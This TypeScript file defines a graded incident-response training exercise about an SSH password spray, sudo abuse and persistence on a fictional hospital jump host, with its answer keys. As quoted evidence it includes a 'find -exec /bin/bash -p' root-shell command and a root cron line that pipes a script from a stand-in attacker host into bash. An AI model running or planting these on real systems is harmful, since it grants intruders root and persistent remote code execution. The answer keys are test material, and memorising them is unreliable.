/**
 * Room "cold-bastion": a Sherlock-style investigation on the analysis
 * workstation (src/lib/machine), over the triage collection from MedCore's SSH
 * jump host mc-bastion-01 (image "cold-bastion", src/lib/missions/machines/coldBastion.ts).
 *
 *   m1  the spray: which hosts, how many names              (fields, fields)
 *   m2  the way in: account, time, host; the session (wtmp)  (fields, fields)
 *   m3  root by sudo, and the account it made                (fields, fields)
 *   m4  persistence, ATT&CK, and the finding                 (fields, fields, report)
 *
 * Every answer below was read off the image with the workstation's own tools;
 * coldBastion.case.test.ts runs those commands and checks they still agree.
 */
import type { MissionTask } from "../types";

const MENTOR = "Noor Willems, Incident Response Lead, MedCore";
const MACHINE = "cold-bastion";

const SCANNERS = ["198.51.100.23", "198.51.100.61", "198.51.100.90", "198.51.100.144", "198.51.100.203", "192.0.2.77", "192.0.2.141"];
const SCANNER_SAY = "That address is internet background noise: it tries generic names (root, admin, test, oracle) a few times a day all month. The overnight spray tried MedCore's own staff and service names, round after round, from one /24.";

// ─── M1. The spray ────────────────────────────────────────────────────────────

export const COLD_BASTION_M1: MissionTask = {
  type: "mission",
  id: "cold-bastion-m1",
  heading: "The Spray: Who Knocked, and with Which Names",
  mentor: MENTOR,
  machine: MACHINE,
  story: "Noor has the triage collection mounted on your workstation. \"Monitoring paged on SSH failures from about one in the morning. This box faces the internet for the device vendors, so it gets knocked on every day: do not report the daily noise. Find the campaign that was different last night, and tell me which hosts ran it and how wide it went.\"",
  objective: "Name the hosts behind the overnight password spray and count the usernames it tried.",
  steps: [
    {
      kind: "fields", id: "spray-ips", xp: 30,
      prompt: "Which source addresses ran the **overnight password spray** (17 November)? List every one.",
      fields: [
        {
          id: "ips", label: "Spray source IPs", format: "set", item: "ip", placeholder: "one per line, or comma separated",
          accept: ["203.0.113.47", "203.0.113.52", "203.0.113.118"],
          coach: "Count failed passwords per source address, then read what each busy address tried and when. The spray is the group that tried MedCore's own account names, a few times each, at regular intervals.",
          traps: [
            { value: "192.168.40.17", say: "192.168.40.17 is in MedCore's staff VPN pool (see README.txt): the on-call admin's single typo before he logged in at 02:57. One failure is not a spray.", item: true },
            { value: "192.168.10.62", say: "192.168.10.62 is an IT staff workstation: an admin who mistyped his own user name on 12 November. Not part of last night.", item: true },
            ...SCANNERS.map(ip => ({ value: ip, say: SCANNER_SAY, item: true })),
          ],
        },
      ],
      hint: "Count `Failed password` lines per source address. On lines for a user that does not exist, two extra words (`invalid user`) push the address two fields right, so count from the end of the line instead: `$(NF-3)`.",
      where: "`grep 'Failed password' var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr`. Then, for each address near the top, look at what it tried: `grep 'Failed password' var/log/auth.log | grep -F 'ADDRESS ' | head`.",
      try: ["cat README.txt", "head -5 var/log/auth.log", "grep -c 'Failed password' var/log/auth.log", "grep 'Failed password' var/log/auth.log | tail -5"],
      worked: "```\n$ grep 'Failed password' var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr\n     28 203.0.113.47\n     28 203.0.113.118\n     27 203.0.113.52\n      7 198.51.100.90\n      5 198.51.100.203\n      ...\n      1 192.168.40.17\n```\nThree addresses with 27-28 failures each, all in 203.0.113.0/24 (one hosting network): **203.0.113.47, 203.0.113.52, 203.0.113.118**. Their lines run from 01:14 to 03:06 on 17 November, in rounds about 22 minutes apart, and they try names such as `admin.vandenberg`, `svc-backup` and `n.smits`. The 198.51.100.x and 192.0.2.x addresses try `root`, `admin`, `test` all month long; 192.168.40.17 is one typo from the VPN pool.",
      debrief: "A spray turns brute force sideways: one or two passwords against many accounts, slowly, from several addresses, so no single account and no single address trips a lockout or a per-IP threshold. That is why it hides behind the daily scanner noise, and why counting per address AND reading what each one tried is the way to separate them.",
    },
    {
      kind: "fields", id: "spray-names", xp: 30,
      prompt: "How wide did the spray go? Count the **distinct usernames** the three spray hosts tried, and list the ones that **exist** on mc-bastion-01.",
      fields: [
        {
          id: "count", label: "Distinct usernames the spray tried", format: "int", accept: ["14"], tolerance: 0,
          coach: "Keep only the three spray addresses, put the user name in one field for both kinds of line, then count unique names.",
          traps: [
            { value: "22", say: "22 is every name in today's failures, the internet scanners and the VPN typo included. Keep only the three spray addresses first." },
            { value: "30", say: "30 is every distinct name in all the rotated logs, a month of scanner noise included. The spray is one night, from three addresses." },
            { value: "8", say: "8 is only the names that do NOT exist (the `invalid user` lines). The names that exist were tried too." },
            { value: "6", say: "6 is only the names that exist on the host. The spray also tried names that do not." },
            { value: "83", say: "83 is the number of failed attempts, not of distinct names. Count each name once." },
          ],
        },
        {
          id: "valid", label: "Sprayed names that exist on the host", format: "set", item: "account", placeholder: "comma separated",
          accept: ["admin.vandenberg", "admin.okafor", "svc-vulnscan", "svc-backup", "ansible", "mcadmin"],
          coach: "sshd says `Invalid user NAME` when the account does not exist; a failure for a real account has no `invalid user`. You can also check each name against etc/passwd.",
        },
      ],
      hint: "Remove the two words `invalid user ` so the name always sits in field 9, keep the spray addresses, then `sort -u`.",
      where: "Keep the three addresses you found: `grep 'Failed password' var/log/auth.log | grep -E 'ADDR1 |ADDR2 |ADDR3 ' | sed 's/invalid user //' | awk '{print $9}' | sort -u` lists the names (`| wc -l` counts them). The names that exist: the same lines with `grep -v 'invalid user'` instead of the `sed`.",
      try: ["grep 'Failed password' var/log/auth.log | head -3", "grep 'Failed password' var/log/auth.log | sed 's/invalid user //' | head -3", "cut -d: -f1 etc/passwd | tail -8"],
      worked: "```\n$ grep 'Failed password' var/log/auth.log | grep -E '203\\.0\\.113\\.(47|52|118) ' \\\n    | sed 's/invalid user //' | awk '{print $9}' | sort -u | wc -l\n14\n```\n**14** names. Six exist on the host (no `invalid user`): **admin.vandenberg, admin.okafor, svc-vulnscan, svc-backup, ansible, mcadmin**. Eight do not: administrator, itadmin, helpdesk, n.smits, svc-emr, k.devries, svc-mssql, sysadmin.",
      debrief: "This list was built for MedCore: real admin names in MedCore's naming style, the service accounts a hospital runs (backup, scanning, EMR, SQL), staff names. Someone harvested them before the attack, from a breach list, a public profile or an earlier foothold. That is worth a line in the report, and a question for whoever owns the account naming standard.",
    },
  ],
};

// ─── M2. The way in ───────────────────────────────────────────────────────────

export const COLD_BASTION_M2: MissionTask = {
  type: "mission",
  id: "cold-bastion-m2",
  heading: "The Way In: The Password That Worked",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"The failures stop a little after three,\" Noor says. \"Either the list ran out, or the tool got what it came for and finished the round. Find out which. Then rebuild what came next from the login records, not only from auth.log: two sources that agree are worth more than one.\"",
  objective: "Name the account that fell, when and from where the spray got in, and the hands-on session that followed.",
  steps: [
    {
      kind: "fields", id: "way-in", xp: 35,
      prompt: "Which account did the spray get into, at what **exact time (UTC)** did the spray **first** get in, and from which address?",
      fields: [
        {
          id: "account", label: "Compromised account", format: "account", accept: ["svc-vulnscan"],
          coach: "Successful logins say `Accepted`. Look at every one for the night and compare the source addresses with the spray hosts you found.",
          traps: [
            { value: "admin.okafor", say: "admin.okafor logged in with a password at 02:57 from 192.168.40.17, MedCore's VPN pool: the on-call admin paged for a disk alert, after one typo. No spray host is involved." },
            { value: "admin.vandenberg", say: "admin.vandenberg is the first name the spray tried in every round, and every one of those tries failed. His logins come from IT workstations with a key." },
            { value: "svc-backup", say: "svc-backup logs in every night at 01:00 with a key, from the backup server 192.168.30.25. The spray tried it and failed." },
          ],
        },
        {
          id: "time", label: "First successful login by the spray (UTC)", format: "utc", placeholder: "hh:mm or yyyy-mm-dd hh:mm:ss", accept: ["2026-11-17 03:05:52", "03:05"], tolerance: 0,
          coach: "The first `Accepted password` for that account from one of the spray hosts.",
          traps: [
            { value: "03:21", say: "03:21 is the SECOND accepted password for that account: someone coming back by hand from another spray host. The spray's own success came first." },
            { value: "03:21:09", say: "03:21:09 is the SECOND accepted password for that account: someone coming back by hand from another spray host. The spray's own success came first." },
            { value: "02:57", say: "02:57 is the on-call admin's login from the VPN pool, not the spray." },
            { value: "02:57:58", say: "02:57:58 is the on-call admin's login from the VPN pool, not the spray." },
            { value: "01:14", say: "01:14 is the spray's first attempt, and it failed. The question is when it first got in." },
          ],
        },
        {
          id: "ip", label: "Address of that first success", format: "ip", accept: ["203.0.113.52"],
          traps: [
            { value: "203.0.113.118", say: "203.0.113.118 is where the hands-on session came from, 15 minutes later. The spray's success came from another host in the same /24." },
            { value: "192.168.30.31", say: "192.168.30.31 is MedCore's own vulnerability scanner: its weekly password login for this account is on Monday mornings at 02:00, and it is legitimate." },
          ],
          coach: "Read the source address on the first `Accepted password` line for the account.",
        },
      ],
      hint: "`Accepted` lines are the successful logins; the word after it is the method (`password` or `publickey`). List them all for the night.",
      where: "`grep Accepted var/log/auth.log` and read the last few lines; `grep 'Accepted password' var/log/auth.log` narrows it to password logins.",
      try: ["grep -c Accepted var/log/auth.log", "grep Accepted var/log/auth.log | tail -8", "grep 'Accepted password' var/log/auth.log"],
      worked: "```\n$ grep 'Accepted password' var/log/auth.log\nNov 16 02:00:06 mc-bastion-01 sshd[10798]: Accepted password for svc-vulnscan from 192.168.30.31 port 45548 ssh2\nNov 17 02:57:58 mc-bastion-01 sshd[13863]: Accepted password for admin.okafor from 192.168.40.17 port 57334 ssh2\nNov 17 03:05:52 mc-bastion-01 sshd[13926]: Accepted password for svc-vulnscan from 203.0.113.52 port 48963 ssh2\nNov 17 03:21:09 mc-bastion-01 sshd[14280]: Accepted password for svc-vulnscan from 203.0.113.118 port 55203 ssh2\n```\n**svc-vulnscan**, first at **03:05:52 UTC on 17 November**, from **203.0.113.52**. The 16 November login from 192.168.30.31 is MedCore's weekly credentialed scan; okafor's is the on-call admin.",
      debrief: "Look at what the 03:05:52 session did: opened and closed within one second, then the spray carried on with the rest of its list. That is a tool confirming a password, not a person. A person came back at 03:21 from a different host. A spray from several addresses often hands the working credential to yet another address for the hands-on part.",
    },
    {
      kind: "fields", id: "session", xp: 35,
      prompt: "Now the hands-on session, **from wtmp**: which terminal did it get, how long did it last, and where did it come from?",
      fields: [
        {
          id: "tty", label: "Terminal (tty)", format: "text", placeholder: "e.g. pts/7", accept: ["pts/1", "re:^/dev/pts/1$"],
          coach: "In `last` output the second column is the terminal.",
          traps: [{ value: "pts/0", say: "pts/0 belonged to the on-call admin's session at that time (02:57 to 03:47). A second session at the same time gets the next free terminal." }],
        },
        {
          id: "minutes", label: "Duration (minutes)", format: "int", accept: ["46"], tolerance: 1,
          coach: "`last` prints the duration in brackets as (hh:mm); -F shows the exact login and logout times.",
          traps: [
            { value: "49", say: "49 minutes is the on-call admin's session (02:57 to 03:47). Find the line for the compromised account." },
            { value: "0", say: "The 03:05 login lasted a second and never got a terminal, so it is not in wtmp at all. The session here is the one that did." },
          ],
        },
        {
          id: "src", label: "Source address of the session", format: "ip", accept: ["203.0.113.118"],
          traps: [{ value: "203.0.113.52", say: "203.0.113.52 got the password at 03:05. The hands-on session came from another spray host." }],
        },
      ],
      hint: "wtmp is binary, so `cat` cannot read it. `last` reads it, if you point it at the copy with `-f`. Note that `last` cuts user names to 8 characters unless you add `-w`.",
      where: "`last -f var/log/wtmp | head`, then the line for the account you found (its name cut to 8 characters): terminal, address, login and logout, and the duration in brackets. `last -F -w -f var/log/wtmp | head -4` shows full names and seconds.",
      try: ["file var/log/wtmp", "cat var/log/wtmp", "last -f var/log/wtmp | head", "last -F -w -f var/log/wtmp | head -4"],
      worked: "```\n$ last -f var/log/wtmp | head -3\nadmin.va pts/0        192.168.10.62    Tue Nov 17 09:05   still logged in\nsvc-vuln pts/1        203.0.113.118    Tue Nov 17 03:21 - 04:07  (00:46)\nadmin.ok pts/0        192.168.40.17    Tue Nov 17 02:57 - 03:47  (00:49)\n```\n**pts/1**, **46 minutes** (03:21:09 to 04:07:45), from **203.0.113.118**. auth.log agrees: `Accepted password` at 03:21:09 and `Disconnected from user svc-vulnscan 203.0.113.118` at 04:07:45. The top line is the admin who collected the evidence, still logged in when the files were copied.",
      debrief: "wtmp only records sessions that got a terminal, which is why the one-second 03:05 check is missing from it while auth.log has it. That gap is itself evidence: a tool, then a person. Two independent sources that agree to the second (auth.log and wtmp) make the timeline hard to argue with.",
    },
  ],
};

// ─── M3. Root by sudo ─────────────────────────────────────────────────────────

const SUDOERS_OPTIONS = ["/etc/sudoers (the %sudo group rule)", "/etc/sudoers.d/40-vulnscan", "/etc/sudoers.d/50-ansible", "/etc/sudoers.d/60-backup", "/etc/sudoers.d/README"];

export const COLD_BASTION_M3: MissionTask = {
  type: "mission",
  id: "cold-bastion-m3",
  heading: "Root by the Side Door",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"The account that fell belongs to a machine, not a person: it should log in, run its checks and leave. It never needs a terminal, let alone a root shell,\" Noor says. \"Last night it sat at a prompt for most of an hour. sudo writes down every command it is asked to run: read what that session asked for, find the rule that said yes, then see what root did with the time.\"",
  objective: "Show how the compromised account became root and name the account the attacker created.",
  steps: [
    {
      kind: "fields", id: "privesc", xp: 35,
      prompt: "Which sudoers file let the compromised account run a command as root without a password, and which **program** did the attacker abuse to get a root shell?",
      fields: [
        {
          id: "file", label: "The rule that allowed it", format: "choice", options: SUDOERS_OPTIONS, accept: ["/etc/sudoers.d/40-vulnscan"],
          coach: "Read the sudoers drop-ins and find the one that names the compromised account.",
          traps: [
            { value: "/etc/sudoers (the %sudo group rule)", say: "The %sudo rule needs the user's password and covers only members of the sudo group. svc-vulnscan is not in it (see etc/group)." },
            { value: "/etc/sudoers.d/50-ansible", say: "That rule is for the ansible account only. Nothing in the session used ansible." },
            { value: "/etc/sudoers.d/60-backup", say: "That rule is for svc-backup and only for a read-only rsync server." },
            { value: "/etc/sudoers.d/README", say: "README has comments only: no rule." },
          ],
        },
        {
          id: "binary", label: "Program abused for the root shell", format: "choice", options: ["find", "dpkg-query", "ss", "cat", "bash", "rsync"], accept: ["find"],
          coach: "Read the COMMAND= on the sudo line from the hands-on session's terminal.",
          traps: [
            { value: "bash", say: "bash is what came out at the end. sudo was asked to run find, and find's -exec started bash as root. The rule allowed find, not bash." },
            { value: "cat", say: "The rule allows cat only on /etc/shadow, and the attacker's session never ran it. The scanner's own runs use it (TTY=unknown)." },
            { value: "dpkg-query", say: "dpkg-query is in the rule and the scanner uses it, but the attacker did not." },
          ],
        },
      ],
      hint: "sudo logs the user, the terminal and the full command. `TTY=pts/N` is a person at a prompt (the hands-on session's terminal is in wtmp); `TTY=unknown` is a job running without a terminal.",
      where: "`grep 'sudo:' var/log/auth.log | grep ACCOUNT | grep 'TTY=pts'`, then `grep -r ACCOUNT etc/sudoers etc/sudoers.d` for the rule. The account's own history agrees: `cat home/ACCOUNT/.bash_history`.",
      try: ["grep 'sudo:' var/log/auth.log | grep -v pam_unix | tail", "ls -l etc/sudoers.d", "ls -la home"],
      worked: "```\n$ grep 'sudo:' var/log/auth.log | grep 'svc-vulnscan : TTY=pts'\nNov 17 03:22:40 ... sudo:   svc-vulnscan : TTY=pts/1 ; ... COMMAND=list\nNov 17 03:24:15 ... sudo:   svc-vulnscan : TTY=pts/1 ; ... COMMAND=/usr/bin/find /tmp -maxdepth 0 -exec /bin/bash -p ; -quit\n$ cat etc/sudoers.d/40-vulnscan\nsvc-vulnscan ALL=(root) NOPASSWD: /usr/bin/dpkg-query, /usr/bin/find, /usr/sbin/ss, /usr/bin/cat /etc/shadow\n```\n**/etc/sudoers.d/40-vulnscan** grants **find** as root with no password. `sudo -l` (COMMAND=list) showed the attacker the rule; `find ... -exec /bin/bash -p` turned it into a root shell. The root session closed at 04:06:58, 47 seconds before the logout.",
      debrief: "\"Only the commands the scan needs\" sounds narrow, but any program that can start another program (find -exec, tar --checkpoint-action, less, vim, awk) is a full root grant when sudo allows it without arguments. Pin the arguments in the rule, or better, give the scanner its own key-only account with no shell.",
    },
    {
      kind: "fields", id: "backdoor", xp: 30,
      prompt: "As root, the attacker made an account to come back with. Which account, when (UTC), and which group did it get?",
      fields: [
        {
          id: "account", label: "New account", format: "account", accept: ["mc-maint"],
          coach: "Account changes have their own programs and their own log lines: useradd, usermod, passwd.",
          traps: [
            { value: "svc-vulnscan", say: "svc-vulnscan is the account they came in through. The question is the one they created." },
            { value: "mcadmin", say: "mcadmin is MedCore's local admin account from the install in March 2024 (UID 1000)." },
          ],
        },
        {
          id: "time", label: "Created at (UTC)", format: "utc", placeholder: "hh:mm", accept: ["2026-11-17 03:29:02", "03:29"], tolerance: 0,
          traps: [{ value: "03:30", say: "03:30 is when the account was added to a group. It was created a minute earlier." }],
        },
        {
          id: "group", label: "Group that gives it root", format: "text", accept: ["sudo", "re:^%?sudo$"],
          coach: "The usermod line names the group; etc/group shows who is in it.",
          traps: [{ value: "root", say: "Not the root group: a group that /etc/sudoers allows to run anything as root." }],
        },
      ],
      hint: "Search auth.log for the account tools: useradd, usermod, passwd.",
      where: "`grep -E 'useradd|usermod|passwd\\[' var/log/auth.log`. Check it against `tail -3 etc/passwd` and `grep sudo etc/group`.",
      try: ["tail -3 etc/passwd", "grep -E 'useradd|usermod' var/log/auth.log", "grep sudo etc/group"],
      worked: "```\nNov 17 03:29:02 ... useradd[14304]: new user: name=mc-maint, UID=1006, ... from=/dev/pts/1\nNov 17 03:29:40 ... passwd[14311]: pam_unix(passwd:chauthtok): password changed for mc-maint\nNov 17 03:30:11 ... usermod[14333]: add 'mc-maint' to group 'sudo'\n```\n**mc-maint**, created at **03:29:02 UTC**, given a password, then added to **sudo**. `from=/dev/pts/1` ties it to the attacker's terminal.",
      debrief: "The name was picked to blend in: `mc-` is MedCore's own prefix. A password plus the sudo group is a complete second way in that survives a reset of svc-vulnscan's password. Look for new accounts in etc/passwd (the last UIDs) and the useradd line: both say when and from which terminal.",
    },
  ],
};

// ─── M4. Persistence, ATT&CK and the finding ──────────────────────────────────

export const COLD_BASTION_M4: MissionTask = {
  type: "mission",
  id: "cold-bastion-m4",
  heading: "What Stays Behind: Persistence and the Finding",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"A new account is the loud part,\" Noor says. \"Operators who plan to come back leave two or three doors, and the quiet ones do not write log lines. The change board meets at noon: I need every door, the techniques mapped, and a finding they can act on.\"",
  objective: "Find every persistence mechanism, map the case to ATT&CK, and write the finding.",
  steps: [
    {
      kind: "fields", id: "persistence", xp: 40,
      prompt: "Besides the new account, the attacker left an **SSH key** and a **scheduled job**. Which files, where does the job fetch from, and how often does it run?",
      fields: [
        {
          id: "keys", label: "authorized_keys file with the planted key", format: "choice",
          options: ["/root/.ssh/authorized_keys", "/home/svc-vulnscan/.ssh/authorized_keys", "/home/svc-backup/.ssh/authorized_keys", "/home/ansible/.ssh/authorized_keys", "/home/mcadmin/.ssh/authorized_keys", "/home/admin.vandenberg/.ssh/authorized_keys"],
          accept: ["/home/svc-vulnscan/.ssh/authorized_keys"],
          coach: "Compare the modification times of the authorized_keys files, and read what root ran (root/.bash_history).",
          traps: [
            { value: "/home/svc-backup/.ssh/authorized_keys", say: "That key is restricted to the backup server (from=\"192.168.30.25\") and unchanged since March 2024." },
            { value: "/root/.ssh/authorized_keys", say: "root has no authorized_keys file in the collection at all." },
          ],
        },
        {
          id: "cron", label: "The planted job's file", format: "choice",
          options: ["/etc/crontab", "/etc/cron.d/e2scrub_all", "/etc/cron.d/e2scrub_reap", "/etc/cron.d/mc-healthcheck", "/var/spool/cron/crontabs/svc-backup"],
          accept: ["/etc/cron.d/e2scrub_reap"],
          coach: "List the cron directories with times (`ls -la`) and read the newest file.",
          traps: [
            { value: "/etc/cron.d/e2scrub_all", say: "e2scrub_all ships with e2fsprogs and is dated 2022. The new file next to it borrows its name to look like it." },
            { value: "/etc/cron.d/mc-healthcheck", say: "mc-healthcheck is MedCore's monitoring job from June 2024 (INC-4410)." },
            { value: "/var/spool/cron/crontabs/svc-backup", say: "svc-backup's crontab stages configs for the nightly pull and was installed in March 2024." },
          ],
        },
        {
          id: "host", label: "Host the job downloads from", format: "domain", accept: ["cdn.pkgmirror-eu.example", "cdn.pkgmirror-eu.example/s/e2r.sh"],
          coach: "Read the job's command line: curl fetches a URL and pipes it into bash.",
        },
        {
          id: "every", label: "Runs every ... minutes", format: "int", accept: ["20"], tolerance: 0,
          coach: "The first field of a cron line is the minute: */N means every N minutes.",
        },
      ],
      hint: "Persistence on Linux lives in a few places: authorized_keys files, /etc/cron.d, /etc/crontab and the users' crontabs. File times tell you what changed last night.",
      where: "`find . -newermt '2026-11-17 03:00' -type f` lists every file changed after the spray began. `ls -la etc/cron.d` sorts out the cron files by date: `cat` the new one. root/.bash_history shows the commands that wrote them.",
      try: ["find . -newermt '2026-11-17 03:00' -type f", "ls -la etc/cron.d", "cat root/.bash_history"],
      worked: "```\n$ find . -newermt '2026-11-17 03:00' -type f\n./etc/cron.d/e2scrub_reap\n./etc/group\n./etc/passwd\n./home/admin.okafor/.bash_history\n./home/svc-vulnscan/.bash_history\n./home/svc-vulnscan/.ssh/authorized_keys\n./README.txt\n./root/.bash_history\n./var/log/auth.log\n./var/log/btmp\n./var/log/wtmp\n$ cat etc/cron.d/e2scrub_reap\n*/20 * * * * root curl -fsSL http://cdn.pkgmirror-eu.example/s/e2r.sh | bash >/dev/null 2>&1\n```\nThe key is in **/home/svc-vulnscan/.ssh/authorized_keys** (written 03:33:27; the scanner never used keys). The job is **/etc/cron.d/e2scrub_reap** (03:38:12): as root, **every 20 minutes**, it pipes a script from **cdn.pkgmirror-eu.example** into bash. auth.log shows its root CRON sessions at :00, :20 and :40 from 03:40 on.",
      debrief: "Three doors, three different resets needed: a password reset of svc-vulnscan does not remove its new key; deleting mc-maint does not stop the cron job; and the cron job can re-create both every 20 minutes with whatever the remote script says. Contain all of them together, and treat the host as untrusted until you know what e2r.sh did.",
    },
    {
      kind: "fields", id: "attack", xp: 30,
      prompt: "Map the case to MITRE ATT&CK (v19): the sub-technique ID for each behavior, written as Txxxx.xxx.",
      fields: [
        {
          id: "spray", label: "The overnight spray", format: "text", placeholder: "Txxxx.xxx", accept: ["T1110.003"],
          traps: [
            { value: "T1110.001", say: "T1110.001 is Password Guessing: many passwords against one account. This was one password tried across many accounts." },
            { value: "T1110", say: "T1110 is the parent technique (Brute Force). Name the sub-technique." },
          ],
          coach: "Brute Force has sub-techniques for guessing, cracking, spraying and stuffing.",
        },
        {
          id: "sudo", label: "Root through the sudo rule", format: "text", placeholder: "Txxxx.xxx", accept: ["T1548.003"],
          traps: [{ value: "T1068", say: "T1068 needs a software bug. Nothing was exploited: sudo did exactly what its rule said." }],
          coach: "Abuse Elevation Control Mechanism has a sub-technique for sudo.",
        },
        {
          id: "account", label: "The new local account", format: "text", placeholder: "Txxxx.xxx", accept: ["T1136.001"],
          traps: [{ value: "T1078.003", say: "T1078.003 (Valid Accounts: Local Accounts) is USING an existing account, which is how svc-vulnscan was used. Creating one is a different technique." }],
          coach: "Create Account has a sub-technique for local accounts.",
        },
        {
          id: "key", label: "The planted SSH key", format: "text", placeholder: "Txxxx.xxx", accept: ["T1098.004"],
          traps: [{ value: "T1021.004", say: "T1021.004 (Remote Services: SSH) is logging in over SSH. Planting a key to keep access is account manipulation." }],
          coach: "Account Manipulation has a sub-technique for SSH authorized keys.",
        },
        {
          id: "cron", label: "The scheduled download", format: "text", placeholder: "Txxxx.xxx", accept: ["T1053.003"],
          traps: [{ value: "T1053", say: "T1053 is the parent (Scheduled Task/Job). Name the cron sub-technique." }],
          coach: "Scheduled Task/Job has a sub-technique for cron.",
        },
      ],
      hint: "Each behavior has its own sub-technique: spraying, sudo, a local account, SSH authorized keys, cron.",
      where: "Brute Force: Password Spraying. Abuse Elevation Control Mechanism: Sudo and Sudo Caching. Create Account: Local Account. Account Manipulation: SSH Authorized Keys. Scheduled Task/Job: Cron. Look each one up in the ATT&CK library.",
      worked: "Spray **T1110.003** (Brute Force: Password Spraying). Sudo **T1548.003** (Abuse Elevation Control Mechanism: Sudo and Sudo Caching). Account **T1136.001** (Create Account: Local Account). Key **T1098.004** (Account Manipulation: SSH Authorized Keys). Cron **T1053.003** (Scheduled Task/Job: Cron). The login itself, with a real account's password, is T1078.003 (Valid Accounts: Local Accounts).",
      debrief: "Mapping each behavior on its own (not the whole case to one technique) is what makes the mapping useful: each ID points at its own detection and its own fix, from a lockout policy for T1110.003 to file monitoring on /etc/cron.d for T1053.003.",
    },
    {
      kind: "report", id: "finding", xp: 40,
      prompt: "The finding for the change board, one slot at a time. Short sentences; every claim from the evidence you read.",
      slots: [
        {
          id: "what", label: "What happened", maxWords: 60, placeholder: "Verdict, the account and how far the attacker got",
          checks: [
            { label: "States the verdict (true positive)", anyOf: ["true positive"] },
            { label: "Names the account that fell (svc-vulnscan)", anyOf: ["svc-vulnscan"] },
            { label: "Says the attacker reached root", anyOf: ["re:\\broot\\b(?!\\s*cause)"] },
          ],
          forbidden: [
            { pattern: "re:(?<!not a )\\bfalse positive\\b", say: "A password that worked from a spray host, a root shell and three planted doors: nothing supports a false positive." },
            { pattern: "re:\\badmin\\.okafor\\b[^.]{0,40}\\b(compromised|attacker|malicious)\\b", say: "admin.okafor's 02:57 login came from MedCore's VPN pool after one typo, and nothing ties it to the spray. Do not put him in the finding as a suspect." },
          ],
        },
        {
          id: "how", label: "How they got in and got root", maxWords: 60, placeholder: "Entry, and the privilege path",
          checks: [
            { label: "Names the entry (a password spray)", anyOf: ["spray"] },
            { label: "Names the sudo rule or the program abused", anyOf: ["40-vulnscan", "re:\\bfind\\b", "sudoers"] },
          ],
        },
        {
          id: "persistence", label: "What they left behind", maxWords: 60, placeholder: "Every way back in",
          checks: [
            { label: "Names the new account (mc-maint)", anyOf: ["mc-maint"] },
            { label: "Names the planted SSH key", anyOf: ["authorized_keys", "ssh key", "public key"] },
            { label: "Names the cron job", anyOf: ["e2scrub_reap", "cron"] },
          ],
        },
        {
          id: "evidence", label: "Evidence (cite the sources)", maxWords: 60, placeholder: "Which file proves which part",
          checks: [
            { label: "Cites auth.log", anyOf: ["auth.log"] },
            { label: "Cites wtmp (or last)", anyOf: ["wtmp", "last -f", "last output"] },
            { label: "Cites the files themselves (sudoers.d, cron.d, authorized_keys, bash_history)", anyOf: ["sudoers.d", "cron.d", "authorized_keys", "bash_history", "etc/passwd"] },
          ],
        },
        {
          id: "actions", label: "Recommended actions", maxWords: 60, placeholder: "Contain, then fix the cause",
          checks: [
            { label: "Removes the attacker's access", anyOf: ["disable", "lock", "remove", "delete", "revoke", "isolate"] },
            { label: "Turns password logins off (keys only)", anyOf: ["PasswordAuthentication", "password auth", "password login", "keys only", "key-only", "key only", "key authentication"] },
            { label: "Fixes the sudo rule", anyOf: ["sudoers", "40-vulnscan", "sudo rule", "re:\\bfind\\b"] },
          ],
        },
      ],
      solution: {
        slots: {
          what: "True positive: svc-vulnscan on mc-bastion-01 was taken over by a password spray, and the attacker reached root.",
          how: "A password spray from 203.0.113.47, .52 and .118 got svc-vulnscan's password at 03:05:52 UTC; at 03:24 the attacker used find, allowed without a password by /etc/sudoers.d/40-vulnscan, to start a root shell.",
          persistence: "A new sudo account mc-maint, an SSH key in svc-vulnscan's authorized_keys, and the cron file /etc/cron.d/e2scrub_reap piping a script from cdn.pkgmirror-eu.example into bash every 20 minutes.",
          evidence: "auth.log (spray, logins, sudo, useradd), wtmp via last -f (pts/1, 03:21 to 04:07 from 203.0.113.118), sudoers.d/40-vulnscan, cron.d/e2scrub_reap, the authorized_keys file and root's bash_history.",
          actions: "Isolate the host, disable svc-vulnscan and mc-maint, remove the key and the cron file, block 203.0.113.0/24, set PasswordAuthentication no, fix the sudo rule, and rebuild after checking what e2r.sh did.",
        },
      },
      hint: "One slot, one job. The checklist looks for the facts, not for length: 60 words is a ceiling.",
      where: "Everything is already in your earlier answers: the verdict, the account, the entry, the sudo rule and program, the three doors left behind, and the file that proves each one.",
      worked: "What: True positive: svc-vulnscan was taken over by a password spray and the attacker reached root.\nHow: Spray from three 203.0.113.x hosts, success 03:05:52 UTC; find via sudoers.d/40-vulnscan gave a root shell at 03:24.\nPersistence: mc-maint in the sudo group, a key in svc-vulnscan's authorized_keys, cron.d/e2scrub_reap fetching from cdn.pkgmirror-eu.example every 20 minutes.\nEvidence: auth.log, wtmp (last -f), sudoers.d, cron.d, authorized_keys, root's bash_history.\nActions: Isolate, disable both accounts, remove the key and the cron file, PasswordAuthentication no, fix the sudo rule, rebuild.",
      debrief: "The root cause is two settings nobody revisited: password logins left on for one scanner (CHG-2291), and a sudo rule that handed that scanner a program able to start a shell. A finding that names both gives the change board something to fix, not just something to clean up.",
    },
  ],
};

export const COLD_BASTION_MISSIONS = { m1: COLD_BASTION_M1, m2: COLD_BASTION_M2, m3: COLD_BASTION_M3, m4: COLD_BASTION_M4 };
